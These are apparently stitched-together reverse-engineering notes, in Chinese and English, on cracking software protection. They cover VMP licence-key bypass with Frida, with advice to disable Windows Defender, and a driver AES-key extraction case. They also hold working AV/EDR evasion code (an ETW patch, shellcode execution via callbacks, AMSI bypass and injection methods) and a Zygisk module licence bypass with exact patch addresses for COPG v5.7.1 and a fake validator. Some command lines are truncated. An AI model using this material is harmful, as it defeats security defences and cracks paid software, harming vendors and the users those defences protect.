**注意：不要 hook 太多函数。** 每个 hook 的 `TypeError` 都会累积，超过 10-15 个 hook 会导致 GUI 不出现或进程崩溃。只 hook 必需的函数（反调试 + 目标分析）。

## Qt6 GUI 交互（关键突破点）

### 问题：Qt6 不响应 Win32 模拟输入

| 方法 | Qt6 响应？ |
|------|-----------|
| `WM_CHAR` 消息 | ❌ |
| `SendInput` (硬件级) | ❌ |
| `keybd_event` | ❌ |
| `mouse_event` | ❌ |
| 剪贴板 + Ctrl+V | ❌ |
| **pywinauto UIA backend** | ✅ |

### 解决方案：pywinauto + UIA

```python
pip install pywinauto comtypes

from pywinauto import Desktop

# 连接已运行的 Qt 窗口
desktop = Desktop(backend='uia')
login = desktop.window(title='登录')  # 窗口标题

# 打印控件树（找到 auto_id）
login.print_control_identifiers()

# 操作 Edit 控件
edit = login.child_window(auto_id='QApplication.LoginClass.key_edit', control_type='Edit')
edit.click_input()
edit.set_edit_text('test1234')
print(edit.get_value())  # 验证输入

# 点击 Button
btn = login.child_window(auto_id='QApplication.LoginClass.login_button', control_type='Button')
btn.click_input()
```

**关键点：**
- Qt6 的 UIA 接口暴露了 `auto_id`（格式：`QApplication.<ClassName>.<widget_name>`）
- `print_control_identifiers()` 是发现控件结构的唯一可靠方法
- 不要用窗口句柄 + 坐标点击，Qt6 不响应

### 找窗口标题

```python
# 列出所有窗口
for w in Desktop(backend='uia').windows():
    try:
        title = w.window_text()
        if title: print(f'  "{title}" class={w.class_name()}')
    except: pass
```

## 离线验证的内存分析

### 步骤 1：扫描验证字符串

VMP 加密了代码，但 **UI 字符串（错误消息等）在运行时必须解密到内存** 才能显示。

```javascript
// Frida 脚本：扫描 UTF-16LE 中文字符串
setTimeout(function() {
    Process.enumerateRanges('r--').forEach(function(range) {
        if (range.size === 0 || range.size > 200*1024*1024) return;
        try {
            var buf = Memory.readByteArray(range.base, range.size);
            var bytes = new Uint8Array(buf);
            for (var i = 0; i < bytes.length - 3; i += 2) {
                var ch = bytes[i] | (bytes[i+1] << 8);
                if (ch >= 0x4E00 && ch <= 0x9FFF) {
                    var str = '', j = i;
                    while (j < bytes.length - 1) {
                        var c = bytes[j] | (bytes[j+1] << 8);
                        if ((c >= 0x4E00 && c <= 0x9FFF) || (c >= 0x3000 && c <= 0x303F) ||
                            (c >= 0xFF00 && c <= 0xFFEF) || (c >= 0x0020 && c <= 0x007E)) {
                            str += String.fromCharCode(c); j += 2;
                        } else break;
                    }
                    if (str.length >= 3) {
                        send('[FOUND] 0x' + range.base.add(i).toString(16) + ': ' + str);
                    }
                    i = j;
                }
            }
        } catch(e) {}
    });
}, 8000); // 等待 VMP 解包
```

### 步骤 2：确定验证类型

```
触发验证 → 观察错误消息：
  "卡密不存在" → 本地数据库/算法校验
  "卡密已过期" → 有时间戳校验
  "网络错误"/"连接失败" → 有网络组件（但可能被防火墙拦截）
  无消息直接关闭 → 可能在等服务端响应
```

### 步骤 3：判断网络 vs 离线

```bash
# 清 DNS 缓存
ipconfig /flushdns

# 触发验证后检查
netstat -ano | findstr <PID>     # 有无 ESTABLISHED/SYN_SENT
ipconfig /displaydns              # 有无新的 DNS 记录
```

**注意：** `netstat -ano` 显示的 TIME_WAIT 连接是历史残留，不算。只看 ESTABLISHED 和 SYN_SENT。

### 步骤 4：离线验证 → x64dbg 深入

如果确认是离线验证，Frida hook 无效（VMP 直接系统调用），需要 x64dbg：

1. 启动 x64dbg → 附加进程
2. 在验证字符串地址（如 `0x143ea2644`）下 **内存访问断点**
3. 触发登录
4. 命中断点 → 回溯调用栈 → 定位验证函数
5. 分析验证算法

## 常见陷阱

| 问题 | 原因 | 解决 |
|------|------|------|
| Frida hook 全部 0 行日志 | VMP 直接系统调用绕过 API hook | 不要反复换 hook 目标，转 Nt* 导出 hook 或其他方案 |
| `frida.attach()` 后进程消失 | VMP 反调试检测 | 必须用 `frida.spawn()` |
| Frida 17.x 报 `TypeError: not a function` | `Module.findExportByName` 和 `Memory.readByteArray` 在 17.x 不可用 | 用 `enumerateExports()` 遍历 + `readU8()` 逐字节读取 |
| Qt6 窗口不响应 SendInput/WmChar | Qt6 自绘控件，不使用 Win32 消息 | 用 pywinauto UIA backend |
| `pywinauto.print_control_identifiers()` 报错 | 没装 comtypes | `pip install comtypes` |
| netstat 看到大量 TIME_WAIT 到某端口 | 历史残留，不是当前连接 | 只看 ESTABLISHED/SYN_SENT |
| 内存扫描找不到中文字符串 | 扫描太早，VMP 还没解包 | setTimeout 等 10-12 秒再扫（8 秒不够） |
| `python3` 在 git-bash 下报错 | MSYS shim 问题 | 统一用 `python` |
| 进程 7 秒后退出码 33 | Windows Defender 拦截 | 分析前加 Defender 排除（见前置条件） |
| Error 225 "文件包含病毒" | Windows Defender 实时保护 | 关闭实时保护或加排除 |
| hook 太多导致 GUI 不出现 | 每个 TypeError 累积导致进程异常 | 只 hook 必需函数（反调试 + 1-2 个分析目标），不超过 10 个 |
| ScyllaHide x64dbg 插件对 VMP 无效 | VMP 检测更深层 | 用 ScyllaHide CLI 注入器（`InjectorCLIx64.exe`）在进程创建前注入 |
| x64dbg 附加 VMP 进程失败 | VMP 反调试检测 | 先用 ScyllaHide CLI 注入，再附加；或放弃 x64dbg 走纯 Frida 方案 |
| Windows Defender Add-MpExclusion 不可用 | PowerShell 模块未加载 | 用注册表或 GUI 方式加排除 |

## x64dbg + MCP 集成（可选）

当 Frida 方案不够用时，可以用 x64dbg 通过 MCP 协议远程控制。

### 安装

```bash
# 1. 下载 x64dbg snapshot
# https://github.com/x64dbg/x64dbg/releases → snapshot_*.zip
# 解压到 C:\x64dbg\release\

# 2. 下载 MCP 插件
# https://github.com/SetsunaYukiOvO/x64dbg-mcp/releases
# x64dbg_mcp.dp64 → C:\x64dbg\release\x64\plugins\

# 3. 下载 ScyllaHide
# https://github.com/x64dbg/ScyllaHide/releases
# ScyllaHideX64DBGPlugin.dp64 + HookLibraryx64.dll → C:\x64dbg\release\x64\plugins\
# scylla_hide.ini → C:\x64dbg\release\x64\
```

### MCP 配置

```json
// C:\x64dbg\release\x64\plugins\x64dbg-mcp\config.json
{
  "server": { "address": "127.0.0.1", "port": 3000 },
  "permissions": {
    "allow_memory_write": true,
    "allow_register_write": true,
    "allow_script_execution": true,
    "allow_breakpoint_modification": true
  },
  "features": {
    "auto_start_mcp_on_plugin_load": true
  }
}
```

### MCP 使用

```bash
# 检查 MCP 是否在线
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'

# 列出可用工具
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"debug_get_state","arguments":{}}}'

# 附加到进程
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"debug_attach_pid","arguments":{"pid":1234}}}'
```

### VMP + x64dbg 的问题

VMP 检测 x64dbg 即使用 ScyllaHide。已验证：
- ScyllaHide x64dbg 插件启用后仍然被检测
- ScyllaHide CLI 注入器（`InjectorCLIx64.exe pid:<PID> HookLibraryx64.dll`）可以成功注入，但 x64dbg 附加仍然失败
- x64dbg 的 `debug_run` 命令会导致 VMP 检测到调试器后 crash（RIP=0x0）

**结论：对于 VMP3.x 保护的程序，x64dbg 方案基本不可行，应走纯 Frida 方案。**

## 工具依赖

```bash
pip install frida-tools pywinauto comtypes psutil
```

## 相关资源
- `vmp-pe-frida-windows.md` — **PE VMP 实战（重点）**：Frida 17.x 兼容写法、Nt* 导出 hook、Windows Defender 排除、x64dbg MCP 集成
- `vmp-elf-protection.md` — ELF VMP 架构（Unicorn + ChaCha20）
- `bypass-case-bt-kami.md` — 普通 UPX 卡密绕过案例
- `bypass-case-tusi-netease.md` — TUSI 定制壳案例
- `bypass-case-cpu-render-shellcode.md` — shellcode 型验证案例

<!-- from windows-av-edr-evasion.md -->
# Windows AV/EDR 规避

> 来源提炼: yaklang/hack-skills (windows-av-evasion)
> 覆盖 AMSI/ETW 绕过、.NET 内存加载、shellcode 执行、进程注入、unhooking、载荷加密、签名规避

## AMSI 绕过

| 类别 | 方法 | 检测风险 |
|------|------|---------|
| 内存修补 | patch `amsi.dll` 的 `AmsiScanBuffer` | 中 |
| 反射 | .NET 反射改 AMSI init flags | 中 |
| 字符串混淆 | 编码/拆分 AMSI 触发串 | 低 |
| PS 降级 | `powershell -Version 2`(无 AMSI) | 低 |
| CLM 绕过 | 逃逸约束语言模式 | 中 |
| COM 劫持 | 重定向 AMSI COM server | 低 |

## ETW 绕过

```csharp
var ntdll = GetModuleHandle("ntdll.dll");
var etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
VirtualProtect(etwAddr, 1, 0x40, out uint old);
Marshal.WriteByte(etwAddr, 0xC3);  // ret
```

## .NET 内存加载

```csharp
byte[] b = File.ReadAllBytes("tool.exe");
Assembly a = Assembly.Load(b);
a.EntryPoint.Invoke(null, new object[] { args });
```

```bash
# Donut: .NET EXE → shellcode
donut -f Rubeus.exe -o rubeus.bin -a 2 -p "kerberoast /outfile:tgs.txt"
```

## Shellcode 执行 (回调 API 代替 CreateThread)

```csharp
IntPtr addr = VirtualAlloc(IntPtr.Zero, (uint)sc.Length, 0x3000, 0x40);
Marshal.Copy(sc, 0, addr, sc.Length);
EnumWindows(addr, IntPtr.Zero);  // 回调执行
```

回调 API: `EnumWindows` / `EnumChildWindows` / `EnumFonts` / `EnumDesktops` / `CertEnumSystemStore` / `EnumDateFormats`。

## 进程注入

| 技术 | API | 检测风险 |
|------|-----|---------|
| CreateRemoteThread | OpenProcess/VirtualAllocEx/WPM/CRT | 高 |
| NtMapViewOfSection | NtCreateSection/NtMapViewOfSection | 中 |
| Process Hollowing | CreateProcess(SUSPENDED)/NtUnmapViewOfSection | 中 |
| Thread Hijacking | SuspendThread/SetThreadContext | 中 |
| Early Bird | CreateProcess+QueueUserAPC | 低-中 |
| Phantom DLL / Module Stomping | 覆盖合法 DLL .text | 低 |

## Unhooking (绕过 EDR API hook)

- 直接 syscall: SysWhispers2/3(编译期 stub)、HellsGate(运行时解析)、HalosGate(邻近未 hook 解析)、TartarusGate。
- 新鲜 ntdll: 从磁盘/KnownDlls/挂起进程读干净 ntdll，覆盖被 hook 的 `.text`。
- 间接 syscall: 跳到 ntdll 内 syscall 指令(返回地址指向 ntdll，不指向自己代码)。

## 载荷加密与混淆

```csharp
// AES / XOR / RC4 加密 shellcode，执行时解密
// sleep 混淆: Ekko(ROP 加密堆栈) / Foliage(APC) / DeathSleep(线程注销)
```

分阶段加载: 阶段1小加密 loader → 阶段2运行时下载加密 payload → 阶段3内存解密执行。

## 签名规避

- 字符串加密: 避免明文 API 名/URL/工具名。
- API hashing: 按 hash 解析而非名称。
- 元数据移除: ConfuserEx/.NET Reactor/Obfuscar、改编译时间戳、删 PDB 路径、删 rich header。

## 决策树

```
PowerShell? → AMSI 绕过 → ETW 绕过 → CLM 绕过或转 C#
.NET 程序集? → 内存 Assembly.Load / Donut 转 shellcode / C2 execute-assembly / BOF
shellcode? → VirtualAlloc+回调 → 注入(按 OPSEC 选) → 内存扫描则加密+sleep 混淆
EDR hook ntdll? → 直接 syscall / 新鲜 ntdll / 间接 syscall
签名检测? → 字符串加密 / API hash / 元数据移除 / 改执行流
全失败 → LOLBins(certutil/mshta/regsvr32) / PsExec/WMI/WinRM / 无文件内存
```

<!-- from windows-compat-pitfalls.md -->
# Windows 兼容性坑点汇总（2026-07-23 实测）

Windows 10 + Git Bash (MSYS) 环境下工具链的已知兼容性问题。

## 工具兼容性

| 工具 | 状态 | 说明 |
|------|------|------|
| ghidra-rpc | ❌ 不可用 | `import fcntl` 失败（Unix API）。源码 `ghidra_rpc/session.py` 直接 import fcntl，socket 路径用 `/tmp/*.sock`。已删除。 |
| IDA `idat -A` | ❌ Standard 不可用 | 许可证限制 error code 1/2。用 IDA headless + ida.dll 替代。 |
| scoop `adb` shim | ❌ 崩溃 | `RC3221225781`。已用 SDK `platform-tools/adb.exe` 覆盖 shim。 |
| scoop `binutils` 包 | ❌ 源挂 | SourceForge URL 404。用 mingw binutils 拷贝到 scoop shims 替代。 |
| scoop `jadx` shim | ⚠️ 偶发 | 找不到主类。用 `scoop/apps/jadx/current/bin/jadx.bat` 直接调。 |
| frida 17.x | ⚠️ API 变更 | `findExportByName` / `Memory.readByteArray` 废弃，用 `enumerateExports()` / `addr.readByteArray()`。 |

## 已修复

| 问题 | 修复方式 |
|------|----------|
| 无 binutils strings/objdump/readelf | 从 `scoop/apps/mingw/current/mingw64/bin/` 拷贝到 `scoop/shims/` |

## 终端编码

Git Bash/MSYS 下 Python 脚本输出可能乱码。解决方案：
```python
# execute_code 中运行 Python 时
env = {**os.environ, "PYTHONIOENCODING": "utf-8"}
subprocess.run([sys.executable, script], env=env)
```

## 网络代理

<!-- from windows-driver-crypto-extraction.md -->
# Windows 驱动加密密钥提取方法论

## 适用场景

Windows 内核驱动（.sys）中硬编码了加密密钥（AES/DES/XOR），用于保护固件、配置文件、EEPROM 数据等。需要提取密钥以解密受保护数据。

## 通用方法

### 1. 字符串定位加密函数

```bash
# 提取驱动中的加密相关字符串
strings driver.sys | grep -iE 'AES|encrypt|decrypt|key|cipher|BCrypt|CryptoAPI'

# 常见 Windows 加密 API 字符串
# BCryptDecrypt, BCryptGenerateSymmetricKey, BCryptOpenAlgorithmProvider
# CIPHER_AES, DecryptDATfile, CreateSymmetricKey
```

### 2. 定位密钥派生函数

大多数驱动不直接存储明文密钥，而是通过密钥派生函数（KDF）生成：

```
常见模式:
  1. 固定字符串 → SHA1/SHA256 → 取前 N 字节作为 AES 密钥
  2. 硬编码种子 + 设备特定数据 → HMAC → 密钥
  3. 嵌入式证书/公钥中提取对称密钥
```

**Capstone 反汇编追踪流程**：

```python
from capstone import *
import struct, re

data = open('driver.sys', 'rb').read()
md = Cs(CS_ARCH_X86, CS_MODE_64)

# 1. 找到加密函数名字符串的文件偏移
str_offset = data.find(b'DecryptDATfile\x00')

# 2. 计算 VA（需要解析 PE 段表）
# .text: VA=0x1000, RawOff=0x400
str_va = 0x1000 + (str_offset - 0x400)

# 3. 找到引用该字符串的 LEA 指令（XREF）
for i in range(0, len(data) - 6):
    if data[i] in (0x48, 0x4c) and data[i+1] == 0x8d:
        modrm = data[i+2]
        if (modrm & 0xc7) == 0x05:  # RIP-relative
            disp = struct.unpack('<i', data[i+3:i+7])[0]
            inst_va = 0x1000 + (i - 0x400)
            target = inst_va + 7 + disp
            if target == str_va:
                print(f'XRef at VA=0x{inst_va:08x}')

# 4. 从 XREF 反汇编上下文，追踪密钥加载
# 关注 LEA 指令加载的数据地址 → 可能是密钥或 KDF 参数
```

### 3. 追踪 BCrypt API 调用链

Windows 驱动常用 BCrypt API 做加密。调用链：

```
BCryptOpenAlgorithmProvider  → 打开算法（AES/SHA1）
BCryptGetProperty            → 获取 BlockLength/ObjectLength
BCryptGenerateSymmetricKey   → 从密钥材料生成密钥对象
BCryptDecrypt / BCryptEncrypt → 执行加解密
```

**关键参数追踪**：
- `BCryptGenerateSymmetricKey` 的 `pbKeyMaterial` 参数 = 密钥材料（通常是 SHA1/SHA256 哈希输出）
- `BCryptHashData` 的输入 = KDF 的输入数据（可能是硬编码字符串）

### 4. 提取 KDF 输入

```python
# 找到 BCryptHashData 调用前的数据加载
# LEA rdx, [rip+disp]  → 数据指针
# mov r9d, size         → 数据大小

# 读取目标地址的数据
target_foff = raw_offset + (target_va - section_va)
kdf_input = data[target_foff:target_foff+data_size]
print(f"KDF input: {kdf_input} ({kdf_input.hex()})")
```

### 5. 验证密钥

```python
from Crypto.Cipher import AES
import hashlib

# 尝试不同 KDF
candidates = [
    hashlib.sha1(b"HARDCODED_STRING").digest()[:16],  # SHA1 取前16字节
    hashlib.sha256(b"HARDCODED_STRING").digest()[:16], # SHA256 取前16字节
    b"\x01\x02\x03\x04..."  # 直接硬编码的密钥
]

encrypted_data = open('encrypted_file', 'rb').read()

for key in candidates:
    cipher = AES.new(key, AES.MODE_ECB)
    decrypted = cipher.decrypt(encrypted_data[:16])
    # 检查解密结果是否有已知魔数（文件头、签名等）
    if b'KnownMagic' in decrypted or is_printable(decrypted):
        print(f"Key found: {key.hex()}")
        break
```

## 案例：MTK WiFi 驱动 DAT 文件解密

**目标**：MediaTek MT7920 WLAN 驱动（mtkwl6ex.sys）的 DAT 配置文件

**发现过程**：
1. `strings mtkwl6ex.sys | grep -i decrypt` → 找到 `DecryptDATfile` 函数名
2. Capstone 反汇编 XREF → 追踪到 BCrypt 调用链
3. 发现 SHA1 算法调用 + `BCryptGenerateSymmetricKey`
4. 追踪 `BCryptHashData` 的输入数据 → VA 0x183610 处 8 字节: `MEDIATEK`
5. 计算: `SHA1("MEDIATEK")[:16] = eed40f5ee97cbb7b8a99157dcaeb3bd0`
6. 验证: AES-ECB 解密第一块 → `____Mediatek____` (MediaTek 魔数头)

**密钥派生**：
```
输入: "MEDIATEK" (8 bytes, ASCII)
KDF:  SHA1
密钥: SHA1("MEDIATEK") 的前 16 字节 (AES-128)
模式: AES-ECB
```

**DAT 文件结构**：
```
偏移 0x00-0x0F: ____Mediatek____ (解密后的魔数头)
偏移 0x10+:     加密的 EEPROM/固件/校准数据
```

**陷阱**：
- DAT 文件不是纯 EEPROM 镜像，MAC 地址不在文件中
- MT7920 的 MAC 存储在芯片 eFuse（一次性编程）中
- MCU 固件直接从 eFuse 读取 MAC，不经过 DAT 文件
- DAT 文件实际是固件+校准数据包，EEPROM 数据由芯片内部提供

## 案例：MTK 芯片 EEPROM 架构

**MT7920/MT7921/MT7922 EEPROM 访问路径**：

```
Linux:  mt76 驱动 → MCU 命令 EFUSE_ACCESS (0x01) → 读 eFuse
Windows: MTK 驱动 → 解密 DAT 文件 → 发送到 MCU → MCU 使用 eFuse 或 SRAM buffer

MCU 命令:
  MCU_EXT_QUERY(EFUSE_ACCESS)       = 0x01  # 读 eFuse
  MCU_EXT_CMD(EFUSE_BUFFER_MODE)    = 0x21  # 切换 eFuse/buffer 模式

Buffer Mode:
  EE_MODE_EFUSE  = 0  # 使用芯片 eFuse（默认，只读）
  EE_MODE_BUFFER = 1  # 使用 MCU SRAM（可写，重启丢失）
```

**EEPROM MAC 地址**：
- 位置: eFuse 内部，由 MCU 固件直接读取
- Linux debugfs: `/sys/kernel/debug/ieee80211/phy0/mt76/eeprom` (只读 0400)
- Windows: 通过 DAT 文件发送到 MCU，但 MAC 不在 DAT 中

**永久修改 MAC 的可行路径**：
1. MCU Buffer Mode（重启丢失，需自启脚本重发）
2. Linux mt76 debugfs 改为可写（需修改内核）
3. CH341A 编程器直接写 SPI Flash（如果有外置 EEPROM）

## PE 文件解析要点

```
# PE 段表解析
pe_offset = struct.unpack('<I', data[0x3c:0x40])[0]
num_sections = struct.unpack('<H', data[pe_offset+6:pe_offset+8])[0]
optional_header_size = struct.unpack('<H', data[pe_offset+20:pe_offset+22])[0]
section_start = pe_offset + 24 + optional_header_size

# VA ↔ 文件偏移转换
def va_to_file_offset(va, sections):
    for name, (sec_va, sec_raw, sec_size) in sections.items():
        if sec_va <= va < sec_va + sec_size:
            return sec_raw + (va - sec_va)
    return None
```

## 常见陷阱

| 问题 | 原因 | 解决 |
|------|------|------|
| 解密后 MAC 地址不在文件中 | DAT 文件不是纯 EEPROM 镜像 | MAC 在芯片 eFuse 中，需 MCU 命令读取 |
| Capstone CALL 目标地址异常 | IAT 间接调用，非直接调用 | 检查 `call [rip+disp]` 模式 |
| SHA1 输入不是密钥本身 | 使用了 KDF（密钥派生函数） | 追踪 BCryptHashData 的输入参数 |
| AES-ECB 解密结果无意义 | 模式错误（可能是 CBC） | 尝试 CBC（前块作 IV）或零 IV |
| eFuse 写入无效 | eFuse 是 OTP（一次性编程） | 只能 0→1，不能 1→0；用 buffer mode 替代 |

<!-- from zygisk-module-license-bypass.md -->
# Zygisk Module License Bypass

## Architecture

Zygisk modules (KernelSU/Magisk) with PRO licensing typically follow this pattern:

```
JS UI (WebUI)
  → ksu.exec("copg_lic status")    # shell command to root helper
  → copg_lic binary                 # standalone validator
  → pipe/socket back to .so         # 1-byte response (1=valid, 0=invalid)
  → context[+0x1C] = flag           # license flag in memory
  → CMP flag, #1; B.NE → skip PRO  # feature gate
```

### Key Files in a Zygisk Module ZIP

| File | Role |
|------|------|
| `zygisk/arm64-v8a.so` | Main native module (arm64) |
| `zygisk/x86_64.so` | Emulator variant |
| `zygisk/armeabi-v7a.so` | 32-bit variant |
| `webroot/js/copg-data.js` | Bridge layer (ksu.exec wrapper) |
| `webroot/js/license.js` | License UI |
| `webroot/config.json` | KsuWebUI manifest |

The `copg_lic` binary is NOT in the ZIP — it lives on-device at `/data/adb/modules/COPG/copg_lic`.

## Detection Strings

```bash
# Quick triage — search for these in the .so
strings arm64-v8a.so | grep -iE 'lic_check|license|CPGL|copg_lic|VALID|GRACE|EXPIRED|REVOKED|FREE|MISMATCH'
```

### Common String Offsets (example from COPG v5.7.1)

| String | Purpose |
|--------|---------|
| `lic_check` | Command sent over pipe to companion |
| `/data/adb/modules/.../license/license.bin` | License file path |
| `CPGL` (43 50 47 4C) | License binary magic header |
| `COPG-L1`, `COPG-L2` | License tier identifiers |
| `ro.build.fingerprint` | Device fingerprint for binding |

## License Verification Flow (arm64)

### Step 1: Companion Entry Receives Command

```asm
; zygisk_companion_entry reads commands from pipe
; Command dispatch compares 8-byte chunks
; "lic_check" = 0x696c5f636865636b + 0x6b
```

### Step 2: Read and Validate License File

```asm
; Open license.bin, read into buffer
; Check file size >= 0x6c (108 bytes minimum)
; Check first 4 bytes == CPGL magic (0x5043_4c47)
; If invalid → set flag = 0, return
```

### Step 3: Cryptographic Verification

```
SHA-256 initialization (0x6a09e667f2bdc928 = h0)
→ Hash license payload
→ Polynomial MAC with 128-bit coefficient table
→ Compare against embedded expected value
→ If mismatch → set flag = 0
→ If match → set flag = 1
```

### Step 4: Feature Gating

```asm
; context structure (x28/r14 register):
; [+0x18] = has some feature configured
; [+0x19] = has PRO features configured
; [+0x1A] = another feature flag
; [+0x1B] = another feature flag
; [+0x1C] = LICENSE FLAG (1=valid, 0=invalid)  ← TARGET
; [+0x110] = tier/level value

; Gate pattern (arm64):
LDRB W8, [X28, #0x1C]    ; load license flag
CMP  W8, #1               ; check if valid
B.NE skip_pro_features    ; ← PATCH THIS to NOP

; Gate pattern (x86_64):
CMP  byte ptr [R14+0x1C], 1
JNE  skip_pro_features    ; ← PATCH THIS to NOP NOP
```

## Patch Strategy

### arm64-v8a: NOP Conditional Branches

Find all `B.NE` instructions that check `[context, #0x1C]`:

```python
# Pattern: LDRB Wn, [X28, #0x1C]; CMP Wn, #1; B.NE target
# Patch: NOP = 0xD503201F

# In COPG v5.7.1, three gates:
# 0x78da4: B.NE → NOP  (carrier/SIM spoofing)
# 0x78df4: B.NE → NOP  (location spoofing)
# 0x78e3c: B.NE → NOP  (remaining PRO features)
```

### x86_64: NOP Conditional Jumps

```python
# Pattern: CMP byte ptr [R14+0x1C], 1; JNE target
# Patch: NOP NOP = 0x90 0x90

# In COPG v5.7.1, three gates:
# 0x69da0: JNE → NOP NOP
# 0x69de7: JNE → NOP NOP
# 0x69e24: JNE → NOP NOP
```

### Generic Patch Script

```python
from elftools.elf.elffile import ELFFile

def patch_license_gates(so_path, gates):
    """
    gates: list of (addr, original_bytes, patch_bytes)
    """
    with open(so_path, 'rb') as f:
        elf = ELFFile(f)
        text = elf.get_section_by_name('.text')
        text_offset = text['sh_offset']
        text_addr = text['sh_addr']

    with open(so_path, 'rb') as f:
        data = bytearray(f.read())

    for addr, orig, patch in gates:
        off = text_offset + (addr - text_addr)
        assert data[off:off+len(orig)] == orig, f"Mismatch at {hex(addr)}"
        data[off:off+len(patch)] = patch

    out = so_path.replace('.so', '-patched.so')
    with open(out, 'wb') as f:
        f.write(data)
    return out
```

## Alternative: Fake copg_lic Script

If patching .so is not feasible, replace the `copg_lic` binary with a script:

```bash
#!/system/bin/sh
case "$1" in
  status) echo "state=VALID"; echo "tier=COPG-L2"; echo "expiry=0";;
  enroll) echo "COPG1-0000-0000-0000-0000";;
esac
```

**Caveat**: The .so also validates license.bin directly via pipe. Fake copg_lic alone may not suffice — the .so's internal lic_check reads the file independently. Best approach: combine both (fake copg_lic + patched .so).

## Pitfalls

| Issue | Cause | Fix |
|-------|-------|-----|
| Patching only JS UI | JS is display-only; real check is in .so | Must patch .so |
| copg_lic not in ZIP | It's an on-device binary, not distributed in the webroot | Analyze .so instead |
| armeabi-v7a different structure | Thumb-2 encoding, different register allocation | Separate analysis needed |
| Module update overwrites patch | OTA/module update replaces .so | Re-patch after each update |
| Only patching one gate | Multiple independent gates for different PRO features | Find and patch ALL gates |
| SHA-256 + MAC makes forging hard | Custom polynomial MAC with embedded coefficients | Easier to bypass gates than forge license |
| `strings` command not available on Windows | git-bash/MSYS may lack it | Use Python regex on binary |

## Finding License Flag Gates (General Approach)

1. Export symbols → find `zygisk_companion_entry`
2. Search for license file path string → find ADRP+ADD references
3. Trace from file read → CPGL magic check → SHA-256 → flag store
4. Find all `LDRB Wn, [context, #0x1C]` followed by `CMP #1; B.NE`
5. NOP all conditional branches that gate on the flag

